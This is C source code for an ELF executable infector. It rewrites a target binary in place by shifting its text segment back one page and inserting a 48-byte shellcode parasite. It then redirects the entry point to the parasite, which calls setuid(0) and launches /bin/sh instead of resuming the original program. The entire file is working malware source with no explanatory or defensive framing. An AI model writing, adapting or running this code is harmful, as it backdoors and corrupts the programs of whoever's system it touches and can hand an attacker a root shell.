#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <elf.h>
#include <stdint.h>

#define PAGE_SIZE 4096
#define TMP "./infected"

uint8_t *parasite =
    "\x48\x31\xff\xb0\x69\x0f\x05"
    "\x48\x31\xd2\x48\xbb\xff\x2f\x62\x69\x6e\x2f\x73\x68"
    "\x48\xc1\xeb\x08\x53\x48\x89\xe7\x48\x31\xc0\x50\x57"
    "\x48\x89\xe6\xb0\x3b\x0f\x05"
    "\x6a\x01\x5f\x6a\x3c\x58\x0f\x05";

void main(int argc, char *argv[])
{
    struct stat sb;
    int fd = open(argv[1], O_RDWR);
    fstat(fd, &sb);
    uint8_t *mem = mmap(NULL, sb.st_size + PAGE_SIZE,
                        PROT_READ | PROT_WRITE | PROT_EXEC,
                        MAP_PRIVATE, fd, 0);
    close(fd);

    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)mem;
    Elf64_Phdr *phdr = (Elf64_Phdr *)&mem[ehdr->e_phoff];
    Elf64_Shdr *shdr = (Elf64_Shdr *)&mem[ehdr->e_shoff];

    Elf64_Addr pva = 0;

    // patch TEXT segment
    for (int i = 0; i < ehdr->e_phnum; i++)
    {
        if (phdr[i].p_type == PT_LOAD && phdr[i].p_offset == 0)
        {
            pva = phdr[i].p_vaddr - PAGE_SIZE;
            phdr[i].p_vaddr -= PAGE_SIZE;
            phdr[i].p_paddr -= PAGE_SIZE;
            phdr[i].p_filesz += PAGE_SIZE;
            phdr[i].p_memsz += PAGE_SIZE;
            for (int j = i + 1; j < ehdr->e_phnum; j++)
                phdr[j].p_offset += PAGE_SIZE;
            break;
        }
    }

    // patch sections
    for (int i = 0; i < ehdr->e_shnum; i++)
        if (shdr[i].sh_addr >= pva)
            shdr[i].sh_offset += PAGE_SIZE;

    // redirect entry point
    ehdr->e_entry = pva;

    // write infected file
    int out = open(TMP, O_CREAT | O_WRONLY | O_TRUNC, 0755);
    uint8_t zeros[PAGE_SIZE] = {0};
    size_t hdr_size = sizeof(Elf64_Ehdr) + ehdr->e_phnum * sizeof(Elf64_Phdr);

    write(out, mem, hdr_size);
    write(out, parasite, 48);
    write(out, zeros, PAGE_SIZE - 48);
    write(out, mem + hdr_size, sb.st_size - hdr_size); // original code

    close(out);
    rename(TMP, argv[1]);
    printf("Done. Size: %lu -> %lu\n", sb.st_size, sb.st_size + PAGE_SIZE);
}